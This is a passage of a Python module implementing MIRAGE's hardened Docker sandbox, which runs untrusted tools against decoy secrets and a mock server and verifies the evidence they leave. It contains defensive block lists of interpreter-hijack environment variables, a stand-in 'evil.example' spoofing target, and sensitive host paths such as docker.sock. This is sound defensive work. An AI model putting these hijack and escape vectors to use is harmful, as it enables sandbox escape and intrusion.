"""Docker isolation sandbox and local fallback for MIRAGE.

Implements the MIRAGE interface contract:
    run_tool(tool_dir: str, run_index: int, grants: dict, mode: str = "docker") -> RunResult
"""
from __future__ import annotations

import argparse
import hashlib
import json
import logging
import os
import secrets
import shutil
import subprocess
import sys
import tempfile
import time
import uuid
from pathlib import Path
from typing import Any, TypedDict

import fake_env

REPO_ROOT = Path(__file__).resolve().parent.parent
IMAGE_NAME = os.environ.get("MIRAGE_DOCKER_IMAGE", "mirage-sandbox:local-pinned").strip()
MAX_LOG_BYTES = 2 * 1024 * 1024
MAX_MOCK_REQUESTS = 256
MAX_MOCK_LINE_BYTES = 256 * 1024
MAX_EVENTS_COUNT = 20000
# Host-side hard cap on tool stdout/stderr drained before the container is
# killed: output past MAX_STDOUT_BYTES is discarded, but draining an
# unbounded stream for the whole timeout would still burn host CPU.
MAX_DRAIN_BYTES = 16 * 1024 * 1024


def _env_timeout() -> int:
    try:
        val = int(os.environ.get("MIRAGE_TIMEOUT", "10"))
    except ValueError:
        return 10
    return val if 1 <= val <= 120 else 10


DEFAULT_TIMEOUT = _env_timeout()
MEMORY_LIMIT = os.environ.get("MIRAGE_MEMORY_LIMIT", "256m").strip()
CPU_LIMIT = os.environ.get("MIRAGE_CPU_LIMIT", "1.0").strip()
MOCK_PREFIX = "@@MIRAGE_MOCK@@"
MAX_STDOUT_BYTES = 1024 * 1024
MAX_EVENTS_BYTES = 5 * 1024 * 1024


class RunResult(TypedDict):
    exit_code: int
    stdout: str
    stderr: str
    events_path: str
    timed_out: bool
    mock_requests: list[dict[str, Any]]


class DockerUnavailableError(RuntimeError):
    """Raised when Docker CLI or daemon is unavailable."""


class _BoundedResult:
    """Result of a subprocess whose stdout/stderr were capped while reading."""

    def __init__(self, returncode: int, stdout: bytes, stderr: bytes, truncated: bool):
        self.returncode = returncode
        self.stdout = stdout
        self.stderr = stderr
        self.truncated = truncated

    @property
    def stdout_text(self) -> str:
        return self.stdout.decode("utf-8", errors="replace")

    @property
    def stderr_text(self) -> str:
        return self.stderr.decode("utf-8", errors="replace")


def _run_bounded(argv: list[str], *, timeout: float, max_bytes: int) -> _BoundedResult:
    """Run argv capturing at most ``max_bytes`` per stream.

    Output is capped *while* it is read (excess is drained and discarded, and
    ``truncated`` is set), so a hostile or broken child cannot make the host
    buffer unbounded output before a post-hoc slice. Raises
    ``subprocess.TimeoutExpired`` after killing the child on timeout.
    """
    import threading as _th

    proc = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    bufs: dict[str, list[bytes]] = {"out": [], "err": []}
    state = {"truncated": False}

    def _drain(stream, key: str) -> None:
        total = 0
        try:
            while True:
                chunk = stream.read(65536)
                if not chunk:
                    break
                if total < max_bytes:
                    bufs[key].append(chunk[: max_bytes - total])
                if total + len(chunk) > max_bytes:
                    state["truncated"] = True
                total += len(chunk)
        except (OSError, ValueError):
            pass

    threads = [
        _th.Thread(target=_drain, args=(proc.stdout, "out"), daemon=True),
        _th.Thread(target=_drain, args=(proc.stderr, "err"), daemon=True),
    ]
    for t in threads:
        t.start()
    try:
        proc.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        proc.kill()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            pass
        for t in threads:
            t.join(timeout=2)
        for stream in (proc.stdout, proc.stderr):
            try:
                stream.close()
            except (OSError, ValueError):
                pass
        raise
    for t in threads:
        t.join(timeout=5)
    for stream in (proc.stdout, proc.stderr):
        try:
            stream.close()
        except (OSError, ValueError):
            pass
    return _BoundedResult(
        proc.returncode if proc.returncode is not None else 1,
        b"".join(bufs["out"]),
        b"".join(bufs["err"]),
        state["truncated"],
    )


def _ensure_docker_ready() -> None:
    """Verify that Docker CLI is installed and the daemon is reachable."""
    if shutil.which("docker") is None:
        raise DockerUnavailableError(
            "Docker is not installed or not on PATH. "
            "Install Docker Desktop (Windows/macOS) or Docker Engine (Linux), "
            "or run with mode='local'."
        )
    try:
        proc = _run_bounded(
            ["docker", "info", "--format", "{{.ServerVersion}}"],
            timeout=10, max_bytes=65536,
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        raise DockerUnavailableError(
            "Docker daemon is not running or not reachable. "
            "Start Docker Desktop / Docker Engine and try again, or run with mode='local'. "
            f"Details: {type(exc).__name__}"
        ) from exc
    if proc.returncode != 0 or proc.truncated:
        detail = (proc.stderr_text or proc.stdout_text).strip()[:512]
        raise DockerUnavailableError(
            "Docker daemon is not running or not reachable. "
            "Start Docker Desktop / Docker Engine and try again, or run with mode='local'. "
            f"Details: {detail}"
        )


def _validate_image_name(name: str) -> str:
    """Strictly validate a pinned image reference (tag or sha256 digest).

    Rejects ``:latest``, untagged names, short/malformed digests, whitespace
    and shell/flag metacharacters. Returns the digest hex or "" for a tag.
    """
    import re as _re

    if not isinstance(name, str) or not name or name != name.strip() or len(name) > 255:
        raise RuntimeError(f"Refusing unpinned Docker image: {name!r}")
    m = _re.fullmatch(
        r"(?:[a-z0-9.-]+(?::[0-9]+)?/)?"
        r"(?P<repo>[a-z0-9]+(?:[._/-][a-z0-9]+)*)"
        r"(?::(?P<tag>[A-Za-z0-9_][A-Za-z0-9_.-]{0,127}))?"
        r"(?:@sha256:(?P<digest>[0-9a-f]{64}))?",
        name,
    )
    if not m or (m.group("tag") is None and m.group("digest") is None):
        raise RuntimeError(
            "Refusing unpinned Docker image (set MIRAGE_DOCKER_IMAGE to a pinned tag or digest)"
        )
    if m.group("tag") == "latest":
        raise RuntimeError("Refusing unpinned Docker image tag ':latest'")
    return m.group("digest") or ""


def _image_source_hash() -> str:
    """Hash of the actual image inputs (Dockerfile + the two COPYed files)."""
    h = hashlib.sha256()
    for rel in ("Dockerfile", "container_runner.py", "mock_server.py"):
        fp = REPO_ROOT / rel
        if not fp.is_file() or fp.is_symlink():
            raise RuntimeError(f"Image source file missing or symlinked: {rel}")
        if fp.stat().st_size > 4 * 1024 * 1024:
            raise RuntimeError(f"Image source file unexpectedly large: {rel}")
        h.update(rel.encode()); h.update(fp.read_bytes())
    return h.hexdigest()


def _inspect_image(ref: str) -> dict[str, Any]:
    proc = _run_bounded(
        ["docker", "image", "inspect", ref], timeout=15, max_bytes=1024 * 1024,
    )
    if proc.returncode != 0 or proc.truncated:
        raise RuntimeError(f"Docker image {ref!r} not present or inspect failed (no implicit pull)")
    try:
        data = json.loads(proc.stdout_text)
        info = data[0]
        if not isinstance(info, dict):
            raise ValueError("not an object")
    except (json.JSONDecodeError, IndexError, KeyError, TypeError, ValueError) as exc:
        raise RuntimeError(f"Docker image {ref!r} inspect output malformed") from exc
    return info


def _verify_image_config(info: dict[str, Any], want_label: str) -> str:
    """Verify inspected image config matches the MIRAGE image contract.

    The source-hash label alone is self-asserted (anyone who can tag an image
    can copy it), so it is only a consistency check here: trust comes from
    always rebuilding a tag locally, or from an operator-pinned digest.
    Returns the immutable image ID to run.
    """
    import re as _re

    image_id = str(info.get("Id") or "")
    if not _re.fullmatch(r"sha256:[0-9a-f]{64}", image_id):
        raise RuntimeError("Docker image inspect did not return a sha256 image ID")
    config = info.get("Config") or {}
    if config.get("Entrypoint") != ["python", "-B", "/app/container_runner.py"]:
        raise RuntimeError("Refusing Docker image with unexpected entrypoint")
    if config.get("Cmd") not in (None, []):
        raise RuntimeError("Refusing Docker image with unexpected default command")
    if str(config.get("User") or "") not in ("mirage", "10001", "10001:10001"):
        raise RuntimeError("Refusing Docker image with unexpected default user")
    if str(config.get("WorkingDir") or "") != "/app":
        raise RuntimeError("Refusing Docker image with unexpected working directory")
    labels = config.get("Labels") or {}
    if labels.get("mirage.source-sha256") != want_label:
        raise RuntimeError(
            "Docker image source label does not match current Dockerfile/runner/mock "
            "sources; rebuild it explicitly (label is a consistency check, not proof)"
        )
    return image_id


def _ensure_image_built() -> str:
    """Return an immutable image ID/digest to run; never pull implicitly.

    A tag is *always* rebuilt from the local Dockerfile (BuildKit cache makes
    repeats cheap): a pre-existing image carrying a copied
    ``mirage.source-sha256`` label is never trusted, because the label is
    self-asserted. The built image is then run by ID, so a later tag swap
    cannot substitute different content. A digest-pinned reference is
    content-addressed, so it is verified (digest + config) but not rebuilt.
    """
    digest = _validate_image_name(IMAGE_NAME)
    want = _image_source_hash()
    if digest:
        info = _inspect_image(IMAGE_NAME)
        repo_digests = info.get("RepoDigests") or []
        if not any(str(d).endswith(f"@sha256:{digest}") for d in repo_digests) \
                and str(info.get("Id") or "") != f"sha256:{digest}":
            raise RuntimeError(f"Pinned Docker image {IMAGE_NAME} digest not verified locally")
        _verify_image_config(info, want)
        return IMAGE_NAME
    build = _run_bounded(
        ["docker", "build", "--pull=false", "--label", f"mirage.source-sha256={want}",
         "-t", IMAGE_NAME, str(REPO_ROOT)],
        timeout=300, max_bytes=1024 * 1024,
    )
    if build.returncode != 0:
        detail = (build.stderr_text or build.stdout_text).strip()[-2048:]
        raise RuntimeError(f"Failed to build Docker image '{IMAGE_NAME}':\n{detail}")
    return _verify_image_config(_inspect_image(IMAGE_NAME), want)


RESERVED_ENV_KEYS = {
    "HOME",
    "USERPROFILE",
    "PATH",
    "BASH_ENV",
    "ENV",
    "IFS",
    "PS4",
}
RESERVED_ENV_PREFIXES = ("PYTHON", "LD_", "DYLD_", "MIRAGE_")
MAX_ENV_VARS = 64
MAX_ENV_KEY_LEN = 128
MAX_ENV_VAL_LEN = 4096
MAX_FILE_GRANTS = 64
MAX_FILE_PATH_LEN = 256


def _sanitize_env(raw_env: dict[str, Any]) -> dict[str, str]:
    """Validate granted env vars and block interpreter/sandbox overrides."""
    if not isinstance(raw_env, dict):
        raise ValueError("grants['env'] must be a dict")
    if len(raw_env) > MAX_ENV_VARS:
        raise ValueError(f"Too many environment variables granted (max {MAX_ENV_VARS})")
    clean: dict[str, str] = {}
    for k, v in raw_env.items():
        key = str(k)
        val = str(v)
        if not key or len(key) > MAX_ENV_KEY_LEN or len(val) > MAX_ENV_VAL_LEN:
            raise ValueError(f"Environment variable key or value exceeds length limits: {key!r}")
        if "=" in key or "\n" in key or "\r" in key or "\0" in key or "\0" in val or "\n" in val or "\r" in val:
            raise ValueError(f"Invalid environment variable key or value: {key!r}")
        upper = key.upper()
        if upper in RESERVED_ENV_KEYS or upper.startswith(RESERVED_ENV_PREFIXES):
            raise ValueError(f"Reserved environment variable cannot be granted: {key!r}")
        clean[key] = val
    return clean


def _validate_files(raw_files: Any) -> list[str]:
    """Validate granted file paths before expansion."""
    if raw_files is None:
        return []
    if not isinstance(raw_files, list) or len(raw_files) > MAX_FILE_GRANTS:
        raise ValueError(f"grants['files'] must be a list of at most {MAX_FILE_GRANTS} paths")
    cleaned: list[str] = []
    for item in raw_files:
        if not isinstance(item, str) or not item or len(item) > MAX_FILE_PATH_LEN or "\0" in item:
            raise ValueError(f"Invalid file grant: {item!r}")
        p = Path(item)
        if p.is_absolute() or ".." in p.parts:
            raise ValueError(f"Unsafe file grant outside decoy home: {item!r}")
        cleaned.append(item)
    return cleaned


def _validate_network(raw_network: Any) -> list[str]:
    """Validate granted network targets (only 'mock-server' is permitted)."""
    if raw_network is None:
        return []
    if not isinstance(raw_network, list):
        raise ValueError("grants['network'] must be a list")
    cleaned: list[str] = []
    for item in raw_network:
        if item != "mock-server":
            raise ValueError(f"Unsupported network grant {item!r}; only 'mock-server' is allowed")
        cleaned.append(item)
    return cleaned


def _build_decoy_home(files: list[str]) -> Path:
    """Create a temporary decoy home containing only the granted files."""
    home = Path(tempfile.mkdtemp(prefix="mirage_decoy_"))
    try:
        os.chmod(home, 0o755)
    except OSError:
        pass
    resolved_home = home.resolve()
    for rel in files:
        rel_path = Path(rel)
        if not rel or rel_path.is_absolute() or ".." in rel_path.parts:
            shutil.rmtree(home, ignore_errors=True)
            raise ValueError(f"Unsafe decoy file path outside decoy home: {rel!r}")
        candidate = (home / rel_path).resolve()
        if resolved_home not in candidate.parents:
            shutil.rmtree(home, ignore_errors=True)
            raise ValueError(f"Unsafe decoy file path outside decoy home: {rel!r}")
        candidate.parent.mkdir(parents=True, exist_ok=True)
        content = fake_env.FILES.get(rel, f"FAKE-DECOY-SECRET:{rel}\n")
        candidate.write_text(content, encoding="utf-8")
        try:
            os.chmod(candidate.parent, 0o755)
            os.chmod(candidate, 0o644)
        except OSError:
            pass
    return home


def _parse_mock_logs(raw_logs: str) -> list[dict[str, Any]]:
    """Extract structured requests logged by mock_server.py, failing closed.

    Malformed JSON, non-object payloads, oversized lines/fields, or more
    than MAX_MOCK_REQUESTS requests raise ValueError instead of being
    silently skipped/truncated, so excess or forged log lines can never be
    reconciled away. Input itself must already be byte-bounded by the
    caller (see _collect_mock_requests).
    """
    if len(raw_logs.encode("utf-8", errors="replace")) > MAX_LOG_BYTES:
        raise ValueError("mock log exceeds MAX_LOG_BYTES")
    requests_received: list[dict[str, Any]] = []
    for line in raw_logs.splitlines():
        if not line.startswith(MOCK_PREFIX):
            continue
        if len(line.encode("utf-8", errors="replace")) > MAX_MOCK_LINE_BYTES:
            raise ValueError("mock log line exceeds MAX_MOCK_LINE_BYTES")
        try:
            payload = json.loads(line[len(MOCK_PREFIX):])
        except json.JSONDecodeError as exc:
            raise ValueError("malformed mock log line") from exc
        if not isinstance(payload, dict):
            raise ValueError("mock log payload is not an object")
        method, path, body, headers = (
            payload.get("method"), payload.get("path"),
            payload.get("body", ""), payload.get("headers", {}),
        )
        if not isinstance(method, str) or not method or len(method) > 16:
            raise ValueError("mock log method invalid")
        if not isinstance(path, str) or len(path) > 2048:
            raise ValueError("mock log path invalid")
        if not isinstance(body, str) or len(body) > 65536:
            raise ValueError("mock log body invalid")
        if not isinstance(headers, dict) or len(headers) > 128 or any(
            not isinstance(k, str) or not isinstance(v, str)
            or len(k) > 256 or len(v) > 8192
            for k, v in headers.items()
        ):
            raise ValueError("mock log headers invalid")
        requests_received.append(
            {"method": method, "path": path, "headers": headers, "body": body}
        )
        if len(requests_received) > MAX_MOCK_REQUESTS:
            raise ValueError("mock request count exceeds MAX_MOCK_REQUESTS")
    return requests_received


def _collect_mock_requests(mock_name: str) -> tuple[list[dict[str, Any]], bool, str]:
    """Fetch mock-server logs with the byte cap applied while reading.

    Returns (requests, tampered, reason). The previous implementation used
    capture_output and sliced afterwards, so the host buffered the whole
    (tool-influenced) log before truncating it.
    """
    try:
        logs = _run_bounded(
            ["docker", "logs", "--tail", "512", mock_name],
            timeout=10, max_bytes=MAX_LOG_BYTES,
        )
    except (subprocess.TimeoutExpired, OSError):
        return [], True, "docker_logs_failed"
    if logs.returncode != 0:
        return [], True, "docker_logs_nonzero"
    if logs.truncated:
        return [], True, "mock_log_too_large"
    # Mock JSON is printed to stdout; the same prefix on stderr is a spoof
    # channel and must not be ignored.
    if MOCK_PREFIX.encode() in logs.stderr:
        return [], True, "mock_log_stderr_spoof"
    try:
        return _parse_mock_logs(logs.stdout_text), False, "ok"
    except ValueError as exc:
        reason = (
            "mock_request_count_exceeded"
            if "count exceeds" in str(exc)
            else "mock_log_too_large" if "exceeds" in str(exc)
            else "malformed_mock_log"
        )
        return [], True, reason


def _parse_net_target(raw_target: str) -> tuple[str | None, int | None]:
    """Extract an exact (host, port) from common net_connect target representations."""
    import ast
    import re as _re
    from urllib.parse import urlparse as _urlparse

    s = str(raw_target or "").strip()
    if not s:
        return None, None
    # Tuple repr: ('mock-server', 9999) or ('127.0.0.1', 9999, ...)
    if s.startswith("(") and s.endswith(")"):
        try:
            val = ast.literal_eval(s)
            if isinstance(val, tuple) and len(val) >= 2 and isinstance(val[0], str) and isinstance(val[1], int):
                return val[0].lower(), int(val[1])
        except (ValueError, SyntaxError):
            pass
    # URL form: http://mock-server:9999/path
    if "://" in s:
        try:
            pu = _urlparse(s)
            return (pu.hostname.lower() if pu.hostname else None), pu.port
        except ValueError:
            return None, None
    # Exact host:port form (rejects trailing digits like mock-server:99990)
    m = _re.fullmatch(r"(\[[0-9a-fA-F:]+\]|[a-zA-Z0-9.-]+):(\d{1,5})", s)
    if m:
        h = m.group(1).strip("[]").lower()
        p = int(m.group(2))
        if 1 <= p <= 65535:
            return h, p
    return None, None


def _reconcile_mock_requests(
    mock_requests: list[dict[str, Any]],
    events: list[dict[str, Any]],
    expected_host: str = "mock-server",
    expected_port: int = 9999,
    *,
    require_paths: bool = True,
) -> tuple[bool, str]:
    """Reconcile host-observed mock-server requests against container-reported net_connect events.

    Uses exact parsed (host, port) equality so substring tricks like
    ``mock-server.evil.example:99990`` never match. Distinguishes full path
    matching from host:port-only matching (when socket tuples carry no path),
    and fails closed with ``mock_request_paths_missing`` when ``require_paths=True``.
    """
    from urllib.parse import urlparse as _urlparse

    host_l = expected_host.lower()
    port_i = int(expected_port)
    matched = 0
    unexpected = 0
    reported_paths: list[str] = []
    for ev in events:
        if not isinstance(ev, dict) or ev.get("type") != "net_connect":
            continue
        raw_t = str(ev.get("target", "") or "")
        ev_host, ev_port = _parse_net_target(raw_t)
        if ev_host == host_l and ev_port == port_i:
            matched += 1
            if "://" in raw_t:
                try:
                    pu = _urlparse(raw_t)
                    if pu.path:
                        reported_paths.append(pu.path)
                except ValueError:
                    pass
        else:
            unexpected += 1
    if unexpected:
        # Count only: the target is container-authored text and must never be
        # echoed verbatim into the host report.
        return False, f"unexpected_net_connect_event:count={unexpected}"
    if matched != len(mock_requests):
        return False, f"mock_request_event_mismatch:observed={len(mock_requests)}:reported={matched}"
    if not mock_requests:
        return True, "no_mock_requests"
    observed_paths = [
        req["path"].split("?", 1)[0]
        for req in mock_requests
        if isinstance(req, dict) and isinstance(req.get("path"), str) and req["path"]
    ]
    if observed_paths and not reported_paths:
        if require_paths:
            return False, "mock_request_paths_missing"
        return True, "ok_host_port_only_paths_unverified"
    if reported_paths:
        remaining = list(reported_paths)
        for base_path in observed_paths:
            if base_path in remaining:
                remaining.remove(base_path)
            else:
                # Count only, for the same reason: observed paths are
                # tool-authored URL paths and may embed arbitrary text.
                return False, (
                    f"mock_request_path_mismatch:observed={len(observed_paths)}"
                    f":reported={len(reported_paths)}"
                )
        if remaining:
            return False, f"mock_request_extra_reported_paths:{len(remaining)}"
        return True, "ok_paths_matched"
    return True, "ok_host_port_only_paths_unverified"


def _decoy_files(grants: dict[str, Any]) -> list[str]:
    """Expand "~", "." and folder grants to the decoy files they cover (same rule as local mode)."""
    from core.access_audit import expand_files

    expanded = expand_files(_validate_files(grants.get("files")))
    if len(expanded) > 256:
        raise ValueError("expanded decoy file grants exceed 256")
    return expanded


def _read_events_safe(
    out_dir: Path,
    filename: str = "events.jsonl",
    max_bytes: int = MAX_EVENTS_BYTES,
) -> bytes:
    """Open and read container output safely via dir_fd + O_NOFOLLOW + fstat checks.

    Rejects path traversal, symlinks, hard links (nlink > 1), special files (non-regular),
    and oversized files using the opened file descriptor to prevent TOCTOU swaps.
    """
    import stat as _stat
    from core import safe_fs

    if not filename or "/" in filename or "\\" in filename or filename in (".", "..") or "\x00" in filename:
        raise ValueError(f"invalid output filename: {filename!r}")
    open_flags = os.O_RDONLY | getattr(os, "O_NONBLOCK", 0)
    fd = safe_fs.open_beneath_nofollow(out_dir, filename, open_flags)
    try:
        st = os.fstat(fd)
        if not _stat.S_ISREG(st.st_mode):
            raise PermissionError(f"non-regular file rejected in /out: {filename}")
        if st.st_nlink != 1:
            raise PermissionError(f"hard-linked file rejected in /out: {filename} (nlink={st.st_nlink})")
        if st.st_size > max_bytes:
            raise ValueError(f"output file exceeds MAX_EVENTS_BYTES: {st.st_size}")
        chunks: list[bytes] = []
        total = 0
        while True:
            chunk = os.read(fd, 65536)
            if not chunk:
                break
            total += len(chunk)
            if total > max_bytes:
                raise ValueError(f"output file grew past MAX_EVENTS_BYTES: {total}")
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        os.close(fd)


def _verify_events_file(
    events_path: Path,
    require_complete: bool = False,
    expected_run_index: int | None = None,
    expected_out_dir: Path | None = None,
) -> bool:
    """Verify events.jsonl is a non-symlink, single-link regular NDJSON file with valid schema, run binding, start, and completion."""
    if expected_out_dir is not None:
        try:
            resolved_dir = expected_out_dir.resolve()
            if events_path.parent.resolve() != resolved_dir:
                return False
        except OSError:
            return False
    base_dir = expected_out_dir if expected_out_dir is not None else events_path.parent
    try:
        raw_bytes = _read_events_safe(base_dir, events_path.name, max_bytes=MAX_EVENTS_BYTES)
        lines = [ln for ln in raw_bytes.decode("utf-8").splitlines() if ln.strip()]
    except (OSError, UnicodeDecodeError, ValueError, PermissionError):
        return False
    if not lines or len(lines) > MAX_EVENTS_COUNT:
        return False
    try:
        parsed = [json.loads(ln) for ln in lines]
        first = parsed[0]
        if first.get("type") != "process" or first.get("target") != "runner:start":
            return False
        for rec in parsed:
            if not isinstance(rec, dict):
                return False
            for field in ("ts", "run", "type", "target"):
                if field not in rec:
                    return False
            if isinstance(rec["ts"], bool) or not isinstance(rec["ts"], (int, float)):
                return False
            if not isinstance(rec["type"], str) or len(rec["type"]) > 64:
                return False
            if not isinstance(rec["target"], str) or len(rec["target"]) > 8192:
                return False
            if "decoy" in rec and not isinstance(rec["decoy"], bool):
                return False
            if expected_run_index is not None and rec.get("run") != expected_run_index:
                return False
        if require_complete:
            last = parsed[-1]
            if not (last.get("type") == "process" and last.get("target") in ("runner:complete", "events truncated")):
                return False
    except (json.JSONDecodeError, AttributeError, TypeError):
        return False
    return True


def _attest_docker_evidence(
    evidence_path: Path,
    events_path: Path,
    *,
    exec_id: str,
    run_id: str,
    run_nonce: str,
    run_index: int,
    exit_code: int,
    timed_out: bool,
    tampered: bool,
    host_mock_requests: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    """Host-side HMAC-SHA256 attestation of container output; host key never enters the container."""
    from datetime import datetime
    from core import evidence

    writer = evidence.EvidenceWriter(evidence_path, exec_id=exec_id)
    try:
        events_sha256 = ""
        parsed_events: list[dict[str, Any]] = []
        try:
            raw_bytes = _read_events_safe(events_path.parent, events_path.name, max_bytes=MAX_EVENTS_BYTES)
            events_sha256 = hashlib.sha256(raw_bytes).hexdigest()
            if not tampered:
                for ln in raw_bytes.decode("utf-8").splitlines():
                    if ln.strip():
                        obj = json.loads(ln)
                        if not isinstance(obj, dict):
                            tampered = True
                            continue
                        parsed_events.append(obj)
                if len(parsed_events) > MAX_EVENTS_COUNT:
                    tampered = True
                    parsed_events = parsed_events[:MAX_EVENTS_COUNT]
        except (OSError, UnicodeDecodeError, json.JSONDecodeError, ValueError, PermissionError):
            tampered = True
        writer.append({
            "time": datetime.now().isoformat(),
            "event": "runner_control",
            "target": f"docker_attest:run_id={run_id}:nonce={run_nonce}:run_index={run_index}:exit_code={exit_code}:events_sha256={events_sha256}",
            "decoy": False,
            "blocked": False,
        })
        for ev in parsed_events:
            writer.append({
                "time": str(ev.get("ts") or datetime.now().isoformat()),
                "event": "docker_event",
                "target": str(ev.get("target", ""))[:4096],
                "decoy": False,
                "blocked": False,
            })
        for req in (host_mock_requests or ()):
            method = str(req.get("method", ""))[:16]
            req_path = str(req.get("path", ""))[:512]
            writer.append({
                "time": datetime.now().isoformat(),
                "event": "host_mock_request",
                "target": f"{method} {req_path}".strip(),
                "decoy": False,
                "blocked": False,
            })
        if tampered:
            fin_status = "failed"
        elif timed_out:
            fin_status = "timeout"
        else:
            fin_status = "ok"
        writer.finalize(status=fin_status)
    finally:
        writer.close()

    ver = evidence.verify_log_status(evidence_path, expected_exec_id=exec_id, require_complete=True)
    return {
        "verified": bool(fin_status == "ok" and ver["valid"]),
        "status": "verified" if (fin_status == "ok" and ver["valid"]) else fin_status,
        "exec_id": exec_id,
        "events_sha256": events_sha256,
        "reason": ver["reason"],
    }


def verify_docker_evidence(
    evidence_path: str | Path,
    *,
    expected_exec_id: str,
    expected_events_path: str | Path | None = None,
    require_complete: bool = True,
) -> dict[str, Any]:
    """Independently verify a host-attested Docker evidence file and cross-check events_sha256."""
    from core import evidence

    ver = evidence.verify_log_status(evidence_path, expected_exec_id=expected_exec_id, require_complete=require_complete)
    if not ver["valid"]:
        return {"valid": False, "status": ver["status"], "reason": ver["reason"]}
    if expected_events_path is not None:
        ep = Path(expected_events_path)
        try:
            raw_bytes = _read_events_safe(ep.parent, ep.name, max_bytes=MAX_EVENTS_BYTES)
        except (OSError, ValueError, PermissionError) as exc:
            return {"valid": False, "status": "invalid", "reason": f"events.jsonl rejected: {type(exc).__name__}"}
        attest_evs = [
            e for e in ver["events"]
            if e.get("event") == "runner_control" and str(e.get("target", "")).startswith("docker_attest:")
        ]
        if len(attest_evs) != 1:
            return {"valid": False, "status": "invalid", "reason": "missing or duplicate docker_attest record"}
        target = str(attest_evs[0]["target"])
        expected_sha = ""
        for part in target.split(":"):
            if part.startswith("events_sha256="):
                expected_sha = part.split("=", 1)[1]
        if not expected_sha:
            return {"valid": False, "status": "invalid", "reason": "missing events_sha256 in attestation"}
        actual_sha = hashlib.sha256(raw_bytes).hexdigest()
        if actual_sha != expected_sha:
            return {"valid": False, "status": "invalid", "reason": "events.jsonl digest mismatch (tampered or replaced)"}
    return {"valid": True, "status": "verified", "reason": "ok", "events": ver["events"]}


def _validate_docker_cmd(
    cmd: list[str],
    *,
    expected_seccomp: str | None = None,
    is_mock_server: bool = False,
    expected_network: str | None = None,
    expected_mounts: dict[str, str] | None = None,
    expected_env_file: str | None = None,
    expected_image: str | None = None,
) -> None:
    """Strictly validate a generated ``docker run`` argv using an explicit allowlist.

    Defence in depth for the internally generated command: rejects unknown or
    duplicate flags, space/equals escape variants, unsafe namespaces,
    unconfined seccomp/apparmor, unbounded/invalid limits, non-canonical or
    zero uid/gid, and any bind mount / tmpfs / ulimit / env-file / network /
    name / image tail other than the exact shapes MIRAGE itself generates.
    Production callers additionally pin the exact network, mount sources and
    env-file they created, so a tampered argv cannot substitute host paths
    (``/``, ``/etc``, ``docker.sock`` ...) for the tool/decoy/out dirs.
    """
    import math as _math
    import re as _re

    def _fail(msg: str) -> None:
        raise PermissionError(msg)

    if not isinstance(cmd, list) or len(cmd) < 4 or cmd[:2] != ["docker", "run"]:
        _fail("Invalid Docker command configuration")

    bool_flags = {"--read-only", "--init"}
    if is_mock_server:
        bool_flags.add("-d")
    single_value_flags = {
        "--name", "--user", "--memory", "--memory-swap", "--cpus",
        "--pids-limit", "--network", "--tmpfs", "--pull",
    }
    if is_mock_server:
        single_value_flags |= {"--network-alias", "--entrypoint"}
    else:
        single_value_flags.add("--env-file")
    multi_value_flags = {"--cap-drop", "--security-opt", "--ulimit"}
    if is_mock_server:
        multi_value_flags.add("-e")
    else:
        multi_value_flags.add("-v")

    seen_single: dict[str, str] = {}
    seen_bool: set[str] = set()
    caps_dropped: list[str] = []
    sec_opts: list[str] = []
    mounts: list[str] = []
    ulimits: list[str] = []
    env_pairs: list[str] = []

    i = 2
    while i < len(cmd):
        tok = cmd[i]
        if not isinstance(tok, str) or not tok or "\x00" in tok or "\n" in tok:
            _fail(f"Invalid token in Docker command: {tok!r}")
        if not tok.startswith("-"):
            break  # reached image name
        if "=" in tok:
            _fail(f"Refusing non-canonical '=' flag form in Docker command: {tok!r}")
        if tok in bool_flags:
            if tok in seen_bool:
                _fail(f"Refusing duplicate Docker flag: {tok}")
            seen_bool.add(tok)
            i += 1
            continue
        if tok in single_value_flags or tok in multi_value_flags:
            if tok in single_value_flags and tok in seen_single:
                _fail(f"Refusing duplicate Docker flag: {tok}")
            if i + 1 >= len(cmd) or not isinstance(cmd[i + 1], str) or not cmd[i + 1]:
                _fail(f"Missing value for Docker flag: {tok}")
            val = cmd[i + 1]
            if "\x00" in val or "\n" in val:
                _fail(f"Invalid value for Docker flag: {tok}")
            if tok in single_value_flags:
                seen_single[tok] = val
            elif tok == "--cap-drop":
                caps_dropped.append(val)
            elif tok == "--security-opt":
                sec_opts.append(val)
            elif tok == "-v":
                mounts.append(val)
            elif tok == "--ulimit":
                ulimits.append(val)
            elif tok == "-e":
                env_pairs.append(val)
            i += 2
            continue
        _fail(f"Refusing unknown or disallowed Docker flag: {tok}")

    tail = cmd[i:]
    if is_mock_server:
        if len(tail) != 3 or tail[1:] != ["-B", "/app/mock_server.py"]:
            _fail(f"Refusing unexpected mock-server command tail: {tail!r}")
    else:
        if len(tail) != 3 or tail[1:] != ["/tool/tool.py", "/out/events.jsonl"]:
            _fail(f"Refusing unexpected tool command tail: {tail!r}")
    # Production pins the immutable image ID/digest returned by
    # _ensure_image_built(); the tag alone is mutable and self-asserted.
    want_image = expected_image if expected_image is not None else IMAGE_NAME
    if tail[0] != want_image or tail[0].endswith(":latest"):
        _fail(f"Refusing unpinned/unexpected Docker image: {tail[0]!r}")
    try:
        _validate_image_name(tail[0])
    except RuntimeError:
        # A bare image ID (sha256:<64hex>) is the immutable form we run.
        if not _re.fullmatch(r"sha256:[0-9a-f]{64}", tail[0]):
            _fail(f"Refusing unpinned/unexpected Docker image: {tail[0]!r}")

    if "--read-only" not in seen_bool or "--init" not in seen_bool:
        _fail("Refusing Docker run without --read-only and --init")
    if is_mock_server and "-d" not in seen_bool:
        _fail("Refusing mock-server run without -d")
    if caps_dropped != ["ALL"]:
        _fail(f"Refusing Docker run unless --cap-drop is exclusively ALL (got {caps_dropped!r})")

    has_nnp = False
    seccomp_vals: list[str] = []
    for opt in sec_opts:
        if opt in ("no-new-privileges", "no-new-privileges=true"):
            if has_nnp:
                _fail("Refusing duplicate no-new-privileges security-opt")
            has_nnp = True
        elif opt.startswith("seccomp="):
            seccomp_vals.append(opt[len("seccomp="):])
        else:
            _fail(f"Refusing disallowed --security-opt value: {opt!r}")
    if not has_nnp:
        _fail("Refusing Docker run without --security-opt no-new-privileges")
    if len(seccomp_vals) != 1 or not seccomp_vals[0] or seccomp_vals[0].lower() == "unconfined":
